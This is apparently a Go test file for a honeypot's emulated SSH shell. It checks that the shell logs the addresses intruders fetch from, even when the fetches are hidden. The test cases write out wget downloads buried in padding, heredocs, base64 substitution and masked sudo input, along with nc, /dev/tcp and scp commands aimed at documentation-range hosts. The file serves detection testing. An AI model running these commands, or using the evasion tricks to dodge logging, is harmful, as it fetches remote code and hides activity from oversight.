// Copyright 2026 The f0_hpot Authors
// SPDX-License-Identifier: Apache-2.0

package sensors

import (
	"errors"
	"fmt"
	"io"
	"log"
	"math/rand"
	"strings"
	"testing"
	"time"
	"unicode/utf8"

	gossh "golang.org/x/crypto/ssh"
)

// shellRoutes are ways to have the shell act on a wget whose address an
// intruder would rather keep out of the reports (a review's 30 probes).
// addr is the address each one fetches.
func shellRoutes() []struct{ name, user, script, addr string } {
	ff := strings.Repeat("\xff", 170)
	pad := strings.Repeat("p", 130)
	var nine []string
	for i := 0; i < 9; i++ {
		nine = append(nine, fmt.Sprintf("sudo -S id <<< Capt%dx", i))
	}
	trues := strings.Repeat("true\n", 64)
	return []struct{ name, user, script, addr string }{
		{"plain", "alice", "wget http://203.0.113.1/x", "203.0.113.1"},
		{"pipe ff pad", "alice", "echo " + ff + " | wget http://203.0.113.2/x", "203.0.113.2"},
		{"assign prefix ff", "alice", "X=" + ff + " wget http://203.0.113.3/x", "203.0.113.3"},
		{"env ff", "alice", "env A=" + ff + " wget http://203.0.113.4/x", "203.0.113.4"},
		{"redirect ff", "alice", ">/tmp/" + ff + " wget http://203.0.113.5/x", "203.0.113.5"},
		{"sudo -u ff root", "root", "sudo -u " + ff + " wget http://203.0.113.6/x", "203.0.113.6"},
		{"command ff", "alice", "X=" + ff + " command wget http://203.0.113.7/x", "203.0.113.7"},
		{"group ff", "alice", "{ true " + ff + "; wget http://203.0.113.8/x; }", "203.0.113.8"},
		{"subshell ff", "alice", "( true " + ff + "; wget http://203.0.113.9/x )", "203.0.113.9"},
		{"bash -c ff", "alice", "bash -c 'true " + ff + "; wget http://203.0.113.10/x'", "203.0.113.10"},
		{"bash -c pipe ff", "alice", "bash -c 'echo " + ff + " | wget http://203.0.113.11/x'", "203.0.113.11"},
		{"subst ff", "alice", "echo $(true " + ff + "; wget http://203.0.113.12/x)", "203.0.113.12"},
		{"sh heredoc pipe ff", "alice", "sh <<EOF\necho " + ff + " | wget http://203.0.113.13/x\nEOF", "203.0.113.13"},
		{"sh piped script", "alice", "printf 'true\\nwget http://203.0.113.14/x\\n' | sh", "203.0.113.14"},
		{"echo|bash script", "alice", "echo 'wget http://203.0.113.15/x' | bash", "203.0.113.15"},
		{"past 64 reports", "alice", trues + "wget http://203.0.113.16/x", "203.0.113.16"},
		{"sh heredoc 64 then", "alice", "sh <<EOF\n" + trues + "EOF\nwget http://203.0.113.17/x", "203.0.113.17"},
		{"uncaptured pw mask", "alice", strings.Join(nine, "\n") + "\necho 203.0.113.18 | sudo -S id | wget http://203.0.113.18/x", "203.0.113.18"},
		{"long pw mask", "alice", "echo " + pad + "@203.0.113.19/x | sudo -S id | wget http://" + pad + "@203.0.113.19/x", "203.0.113.19"},
		{"pw=address captured", "alice", "echo 203.0.113.20 | sudo -S id | wget http://203.0.113.20/x", "203.0.113.20"},
		{"su -c root", "root", "su -c 'wget http://203.0.113.21/x'", "203.0.113.21"},
		{"sudo bash -c", "root", "sudo bash -c 'wget http://203.0.113.22/x'", "203.0.113.22"},
		{"nohup/time/timeout", "alice", "nohup wget http://203.0.113.23/a; time wget http://203.0.113.23/b; timeout 5 wget http://203.0.113.23/c", "203.0.113.23"},
		{"subst obfuscated", "alice", "wget http://$(echo MjAzLjAuMTEzLjI0 | base64 -d)/x", "203.0.113.24"},
		{"var split", "alice", "A=203.0.113; wget http://$A.25/x", "203.0.113.25"},
		{"exec newline in quotes", "alice", "bash -c 'true\nwget http://203.0.113.26/x'", "203.0.113.26"},
		{"alias def ff", "alice", "X=" + ff + " alias q='wget http://203.0.113.27/x'\nq", "203.0.113.27"},
		{"backtick ff", "alice", "echo `true " + ff + "; wget http://203.0.113.28/x`", "203.0.113.28"},
		{"sh -c pipe in subst", "alice", "echo $(echo " + ff + " | wget http://203.0.113.29/x)", "203.0.113.29"},
		{"heredoc 64-line sh then pipe", "alice", "bash <<EOF\n" + strings.Repeat("true\n", 63) + "echo " + ff + "| wget http://203.0.113.30/x\nEOF", "203.0.113.30"},
	}
}

// For every route, either the address the wget fetches is in some event,
// or the shell does not act on it (wget prints nothing of it).
func TestShellRoutesHideNoAddress(t *testing.T) {
	shortDelays(t, 0, 0, 30*time.Second)
	routes := shellRoutes()
	if len(routes) != 30 {
		t.Fatalf("%d routes", len(routes))
	}
	reported, notActed := 0, 0
	for _, r := range routes {
		out, errs, _, events := runSplit(testShellEnv(t, r.user), r.script, "")
		acted := strings.Contains(out+errs, r.addr) || strings.Contains(out+errs, "Connecting to")
		seen := false
		for _, e := range events {
			for _, v := range e.Detail {
				seen = seen || strings.Contains(fmt.Sprint(v), r.addr)
			}
		}
		switch {
		case seen:
			reported++
		case !acted:
			notActed++
			t.Logf("%s: not acted on", r.name)
		default:
			t.Errorf("%s: the shell acted on %s, in no event", r.name, r.addr)
		}
	}
	t.Logf("%d routes: %d reported the address, %d not acted on", len(routes), reported, notActed)
}

// At its 64th report a session ends, as a dropped connection: the
// command that would be the 65th is not run, in an exec request (here
// with a here-document's script) and at a prompt.
func TestShellSessionEndsAtItsReportCap(t *testing.T) {
	shortDelays(t, 0, 0, 0)
	env := testShellEnv(t, "alice")
	out, errs, _, events := runSplit(env, "sh <<EOF\n"+strings.Repeat("true\n", 64)+"EOF\nwget http://203.0.113.17/x", "")
	if strings.Contains(out+errs, "203.0.113.17") || !env.dropped {
		t.Errorf("exec: the wget answered %q, dropped %v", out+errs, env.dropped)
	}
	if last := events[len(events)-1]; last.Event != "session_truncated" || last.Detail["reason"] != "reports" || len(onlyCommands(events)) != shellMaxCommands {
		t.Errorf("exec: %d commands, last %s %+v", len(onlyCommands(events)), last.Event, last.Detail)
	}

	env = testShellEnv(t, "alice")
	env.PTY = true
	var term strings.Builder
	events = nil
	runShellIO(env, "", strings.NewReader(strings.Repeat("true\r", 64)+"wget http://203.0.113.17/x\rid\r"), &term, func(e shellEvent) { events = append(events, e) })
	if strings.Contains(term.String(), "Connecting") || strings.Contains(term.String(), "uid=") || !env.dropped {
		t.Errorf("at a prompt: %q, dropped %v", term.String(), env.dropped)
	}
	if n := len(onlyCommands(events)); n != shellMaxCommands {
		t.Errorf("at a prompt: %d commands reported", n)
	}

	// Over SSH: the connection ends with no exit status.
	addr, triggers := sshShellServer(t)
	client := sshLogin(t, addr)
	defer client.Close()
	session, err := client.NewSession()
	if err != nil {
		t.Fatal(err)
	}
	got, err := session.CombinedOutput("sh <<EOF\n" + strings.Repeat("true\n", 64) + "EOF\nwget http://203.0.113.17/x")
	var missing *gossh.ExitMissingError
	if err == nil || !errors.As(err, &missing) && !errors.Is(err, io.EOF) || strings.Contains(string(got), "203.0.113.17") {
		t.Errorf("over SSH: %v, %q", err, got)
	}
	time.Sleep(50 * time.Millisecond)
	if tr := commandEvents(triggers, "session_truncated"); len(tr) != 1 || tr[0].Detail["reason"] != "reports" {
		t.Errorf("over SSH: %+v", tr)
	}
}

// Every value masked in a command travels in its event's password field,
// whole up to shellMaxPassword bytes, captured or not: after nine
// captures, the tenth password (an address) is in the command event's
// password field and nowhere else, no log line included. A password over
// 128 bytes is stored the same in its sudo_password event and its
// command's password field.
func TestShellMaskedValuesTravelInThePasswordField(t *testing.T) {
	shortDelays(t, 0, 0, 30*time.Second)
	logged := &lockedLog{}
	prev := log.Writer()
	log.SetOutput(logged)
	t.Cleanup(func() { log.SetOutput(prev) })
	addr, triggers := sshShellServer(t)
	var lines []string
	for i := 0; i < 9; i++ {
		lines = append(lines, fmt.Sprintf("sudo -S id <<< Capt%dx", i))
	}
	long := strings.Repeat("p", 130) + "@203.0.113.19/x"
	lines = append(lines, "echo 203.0.113.18 | sudo -S id | wget http://203.0.113.18/x")
	client := sshLogin(t, addr)
	session, err := client.NewSession()
	if err != nil {
		t.Fatal(err)
	}
	_, _ = session.CombinedOutput(strings.Join(lines, "\n"))
	client.Close()
	time.Sleep(100 * time.Millisecond)
	inPassword := 0
	for _, tr := range triggers.all() {
		for k, v := range tr.Detail {
			if !strings.Contains(fmt.Sprint(v), "203.0.113.18") {
				continue
			}
			if k == "password" && tr.Detail["event"] == "command" && v == "203.0.113.18" {
				inPassword++
				if tr.Detail["masked"] != true || tr.Detail["command"] != "echo ******** | sudo -S id | wget http://********/x" ||
					fmt.Sprint(tr.Detail["targets"]) != "[http://********/x]" {
					t.Errorf("%+v", tr.Detail)
				}
				continue
			}
			t.Errorf("the address in %v.%s: %v", tr.Detail["event"], k, v)
		}
	}
	if inPassword != 1 {
		t.Errorf("the address is in %d password fields", inPassword)
	}
	if strings.Contains(logged.String(), "203.0.113.18") {
		t.Error("the address is in the log")
	}

	_, _, _, events := runSplit(testShellEnv(t, "alice"), "echo "+long+" | sudo -S id | wget http://"+long, "")
	var stored []string
	for _, e := range events {
		if e.Detail["password"] != nil {
			stored = append(stored, fmt.Sprint(e.Detail["password"]))
		}
	}
	if len(stored) != 2 || stored[0] != long || stored[1] != long {
		t.Errorf("a %d-byte password stored as %q", len(long), stored)
	}
}

// The values of a password field: whole up to shellMaxPassword bytes,
// newline between them, at most shellMaxPasswords bytes in all; the rest
// are counted in passwords_left_out, and still masked.
func TestShellPasswordFieldIsBounded(t *testing.T) {
	shortDelays(t, 0, 0, 30*time.Second)
	var body []string
	for i := 0; i < 12; i++ {
		body = append(body, fmt.Sprintf("echo %c%s | sudo -S -k id", 'a'+i, strings.Repeat("q", 480))) // a line's worth
	}
	_, _, _, events := runSplit(testShellEnv(t, "alice"), "bash <<EOF\n"+strings.Join(body, "\n")+"\nEOF", "")
	first := onlyCommands(events)[0]
	pw := fmt.Sprint(first.Detail["password"])
	values := strings.Split(pw, "\n")
	if len(pw) > shellMaxPasswords || len(values) != 8 || first.Detail["passwords_left_out"] != 4 || first.Detail["masked"] != true {
		t.Errorf("%d bytes, %d values, %v left out", len(pw), len(values), first.Detail["passwords_left_out"])
	}
	for _, e := range events {
		if c := fmt.Sprint(e.Detail["command"]); strings.Contains(c, strings.Repeat("q", 100)) {
			t.Errorf("a password in a command: %.40q", c)
		}
	}
}

// A network command's event carries the targets as the shell expanded
// them, at most shellMaxTargets of shellMaxTarget bytes each; the command
// text stays as typed.
func TestShellNetworkCommandsCarryTheirTargets(t *testing.T) {
	shortDelays(t, 0, 0, 30*time.Second)
	for _, c := range []struct{ script, text, targets string }{
		{"wget http://$(echo MjAzLjAuMTEzLjI1 | base64 -d)/x", "wget http://$(echo MjAzLjAuMTEzLjI1 | base64 -d)/x", "[http://203.0.113.25/x]"},
		{"A=203.0.113; wget http://$A.25/x", "wget http://$A.25/x", "[http://203.0.113.25/x]"},
		{"H=203.0.113.26; curl -s http://$H/a; nc -v $H 4444", "curl -s http://$H/a", "[http://203.0.113.26/a]"},
		{"H=203.0.113.27; ssh root@$H", "ssh root@$H", "[root@203.0.113.27]"},
		{"H=203.0.113.28; scp notes.txt root@$H:/tmp", "scp notes.txt root@$H:/tmp", "[root@203.0.113.28:/tmp]"},
		{"H=203.0.113.29; echo x > /dev/tcp/$H/80", "echo x > /dev/tcp/$H/80", "[/dev/tcp/203.0.113.29/80]"},
		{"H=203.0.113.30; nc $H 4444", "nc $H 4444", "[203.0.113.30 4444]"},
	} {
		_, _, _, events := runSplit(testShellEnv(t, "alice"), c.script, "")
		found := false
		for _, e := range onlyCommands(events) {
			if e.Detail["command"] == c.text {
				found = true
				if got := fmt.Sprint(e.Detail["targets"]); got != c.targets {
					t.Errorf("%s: targets %s, want %s", c.script, got, c.targets)
				}
			}
		}
		if !found {
			t.Errorf("%s: no command %q in %q", c.script, c.text, commandTexts(events))
		}
	}
	// At most eight, each cut.
	long := "http://203.0.113.31/" + strings.Repeat("a", 260)
	_, _, _, events := runSplit(testShellEnv(t, "alice"), "wget -q "+strings.Repeat(long+"0 ", 1)+"http://203.0.113.32/1 http://203.0.113.32/2 http://203.0.113.32/3 http://203.0.113.32/4 http://203.0.113.32/5 http://203.0.113.32/6 http://203.0.113.32/7 http://203.0.113.32/8 http://203.0.113.32/9", "")
	targets, _ := onlyCommands(events)[0].Detail["targets"].([]string)
	if len(targets) != shellMaxTargets || len(targets[0]) != shellMaxTarget || targets[7] != "http://203.0.113.32/7" {
		t.Errorf("targets %d: %q", len(targets), targets)
	}
}

// A command a child shell runs from a script is charged to the session's
// work, as a line is.
func TestShellScriptCommandsAreChargedToTheWork(t *testing.T) {
	for _, c := range []struct {
		script string
		lines  int
	}{
		{"printf 'true\\ntrue\\ntrue\\n' | cat", 1},
		{"printf 'true\\ntrue\\ntrue\\n' | sh", 1 + 3},
		{"sh <<EOF\ntrue\ntrue\nEOF", 1 + 2 + 2}, // the line, the body's lines, the commands
	} {
		env := testShellEnv(t, "alice")
		runSplit(env, c.script, "")
		if env.workLines != c.lines {
			t.Errorf("%q: %d lines charged, want %d", c.script, env.workLines, c.lines)
		}
	}
}

// Cleaning shows each byte that is not UTF-8 as one '?', and never makes
// text longer.
func TestReportTextIsNeverLonger(t *testing.T) {
	if got := reportText("a\xffb\xfe\xe2\x82c\u0085d\u200be", 100); got != "a?b???c?d?e" {
		t.Errorf("%q", got)
	}
	r := rand.New(rand.NewSource(5))
	for i := 0; i < 20000; i++ {
		b := make([]byte, r.Intn(40))
		r.Read(b)
		s := string(b)
		for _, n := range []int{len(s), 7, 1000} {
			got := reportText(s, n)
			if len(got) > len(s) || len(got) > n || !utf8.ValidString(got) {
				t.Fatalf("%q, %d: %q", s, n, got)
			}
		}
	}
}

// A sensor holds at most sshMaxSensorSessions session channels open, its
// connections together; one more is refused as a server out of them
// refuses it (resource shortage), reported once a connection; one closed
// makes room.
func TestSSHSessionsAreCappedPerSensor(t *testing.T) {
	addr, triggers := sshTestServer(t, sshConfig{})
	var clients []*gossh.Client
	var open []*gossh.Session
	for len(open) < sshMaxSensorSessions {
		c := sshLogin(t, addr)
		defer c.Close()
		clients = append(clients, c)
		for i := 0; i < sshMaxSessions-2 && len(open) < sshMaxSensorSessions; i++ {
			s, err := c.NewSession()
			if err != nil {
				t.Fatalf("session %d: %v", len(open)+1, err)
			}
			open = append(open, s)
		}
	}
	last := clients[len(clients)-1]
	for i := 0; i < 3; i++ {
		_, err := last.NewSession()
		var refused *gossh.OpenChannelError
		if !errors.As(err, &refused) || refused.Reason != gossh.ResourceShortage || refused.Message != "open failed" {
			t.Fatalf("session %d: %v, want resource shortage, open failed", sshMaxSensorSessions+1, err)
		}
	}
	time.Sleep(50 * time.Millisecond)
	if got := refusals(triggers); len(got) != 1 || got[0].Detail["kind"] != "session" {
		t.Fatalf("want one session refusal reported, got %+v", got)
	}
	_ = open[0].Close()
	deadline := time.Now().Add(3 * time.Second)
	for {
		s, err := last.NewSession()
		if err == nil {
			_ = s.Close()
			break
		}
		if time.Now().After(deadline) {
			t.Fatalf("no room after a session closed: %v", err)
		}
		time.Sleep(20 * time.Millisecond)
	}
}
